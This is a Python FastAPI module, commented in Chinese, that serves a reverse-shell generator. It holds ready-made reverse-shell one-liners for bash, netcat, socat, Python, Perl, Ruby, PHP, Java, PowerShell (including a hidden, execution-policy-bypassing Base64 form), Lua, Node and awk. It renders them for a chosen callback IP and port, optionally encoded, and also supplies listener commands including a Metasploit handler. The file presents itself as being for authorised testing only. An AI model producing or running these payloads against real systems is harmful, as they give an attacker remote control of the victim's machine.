"""工具集：反弹 Shell 生成器。

仅用于已获书面授权的测试环境。所有模板都是公开的经典写法，
不包含任何针对特定目标的利用逻辑。
"""
from __future__ import annotations

import base64
import urllib.parse
from typing import Literal

from fastapi import APIRouter, Query
from pydantic import BaseModel

router = APIRouter()

ShellKind = Literal[
    "bash", "bash196", "sh", "nc", "nc-e", "ncat", "socat",
    "python3", "python2", "perl", "ruby", "php", "java",
    "powershell", "powershell-b64", "lua", "node", "awk",
]


class ShellOption(BaseModel):
    id: str
    name: str
    category: str
    note: str = ""


# 每个模板用 {ip} {port} 占位；有的还需要额外编码，单独处理。
TEMPLATES: dict[str, tuple[str, str, str, str]] = {
    # id: (显示名, 分类, 模板, 备注)
    "bash": ("Bash -i", "Linux", "bash -i >& /dev/tcp/{ip}/{port} 0>&1", "最常见，需要 bash"),
    "bash196": ("Bash 196", "Linux", "0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196", "bash -i 被禁用时试这个"),
    "sh": ("sh -i", "Linux", "sh -i >& /dev/tcp/{ip}/{port} 0>&1", "/dev/tcp 是 bash 特性，sh 里不一定有"),
    "nc": ("nc -e", "Linux", "nc -e /bin/sh {ip} {port}", "需要 nc 编译时带 -e"),
    "nc-e": ("nc 无 -e（mkfifo）", "Linux", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f", "nc 不带 -e 时的替代"),
    "ncat": ("ncat", "Linux", "ncat {ip} {port} -e /bin/sh", "nmap 自带版本"),
    "socat": ("socat", "Linux", "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}", "交互性最好，值得优先试"),
    "python3": ("Python3", "Script", "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'", "目标有 python3 就能用"),
    "python2": ("Python2", "Script", "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'", ""),
    "perl": ("Perl", "Script", "perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'", ""),
    "ruby": ("Ruby", "Script", "ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'", ""),
    "php": ("PHP", "Script", "php -r '$sock=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'", ""),
    "java": ("Java", "Script", "Runtime r = Runtime.getRuntime(); Process p = r.exec(new String[]{\"/bin/sh\",\"-c\",\"bash -i >& /dev/tcp/{ip}/{port} 0>&1\"}); p.waitFor();", "需要能写 Java 代码的场景"),
    "powershell": ("PowerShell", "Windows", "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"", "参数多，建议用下面的 Base64 版"),
    "powershell-b64": ("PowerShell Base64", "Windows", "PLACEHOLDER", "由后端按 UTF-16LE 编码生成，规避引号问题"),
    "lua": ("Lua", "Script", "lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{ip}','{port}');os.execute('/bin/sh -i <&3 >&3 2>&3');\"", "需要 lua-socket"),
    "node": ("Node.js", "Script", "require('child_process').exec('bash -i >& /dev/tcp/{ip}/{port} 0>&1')", ""),
    "awk": ("AWK", "Script", "awk 'BEGIN {s = \"/inet/tcp/0/{ip}/{port}\"; while(42) { do{ printf \"shell>\" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != \"exit\") close(s) }}'", "冷门但 gawk 环境可用"),
}

# PowerShell 的明文模板，Base64 版由它派生
PS_PLAIN = (
    "$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});"
    "$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};"
    "while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){"
    ";$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
    "$sendback = (iex $data 2>&1 | Out-String );"
    "$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
    "$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
    "$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
)


def _render(kind: str, ip: str, port: int) -> str:
    if kind == "powershell-b64":
        plain = PS_PLAIN.replace("{ip}", ip).replace("{port}", str(port))
        utf16 = plain.encode("utf-16-le")
        return (
            "powershell -NoP -NonI -W Hidden -Exec Bypass -Enc "
            + base64.b64encode(utf16).decode()
        )
    name, _cat, tpl, _note = TEMPLATES[kind]
    return tpl.replace("{ip}", ip).replace("{port}", str(port))


@router.get("/reverse-shell")
def reverse_shell(
    ip: str = Query(..., description="回连 IP（你自己的监听机）"),
    port: int = Query(..., ge=1, le=65535),
    kind: str = Query("bash"),
    encoding: str = Query("none", pattern="^(none|base64|url)$"),
):
    """生成一条反弹 shell 命令，可选 base64 / URL 编码。

    只返回字符串，不执行任何东西。用于授权测试时省去手打。
    """
    if kind not in TEMPLATES:
        return {"error": f"未知类型 {kind}", "available": sorted(TEMPLATES)}
    cmd = _render(kind, ip, port)
    name, cat, _tpl, note = TEMPLATES[kind]

    encoded = cmd
    if encoding == "base64":
        encoded = base64.b64encode(cmd.encode()).decode()
    elif encoding == "url":
        encoded = urllib.parse.quote(cmd, safe="")

    return {
        "kind": kind,
        "name": name,
        "category": cat,
        "command": cmd,
        "encoded": encoded,
        "encoding": encoding,
        "note": note,
        "warning": "仅限已获书面授权的测试环境。未授权使用可能构成犯罪。",
    }


@router.get("/reverse-shell/options")
def reverse_shell_options():
    """列出所有可用模板（前端下拉框用）。"""
    return {
        "items": [
            {"id": k, "name": v[0], "category": v[1], "note": v[3]}
            for k, v in TEMPLATES.items()
        ]
    }


@router.get("/listener")
def listener(port: int = Query(..., ge=1, le=65535), kind: str = Query("nc")):
    """生成监听端命令。"""
    listeners = {
        "nc": f"nc -lvnp {port}",
        "nc-nl": f"nc -lvnp {port} -e /bin/bash",  # 少见，但有些 nc 支持
        "ncat": f"ncat -lvnp {port}",
        "rlwrap": f"rlwrap nc -lvnp {port}   # 有历史记录和方向键，体验最好",
        "socat": f"socat file:`tty`,raw,echo=0 tcp-listen:{port}",
        "msf": f"msfconsole -q -x 'use exploit/multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT {port}; run'",
    }
    if kind not in listeners:
        return {"error": f"未知类型 {kind}", "available": sorted(listeners)}
    return {"kind": kind, "command": listeners[kind]}
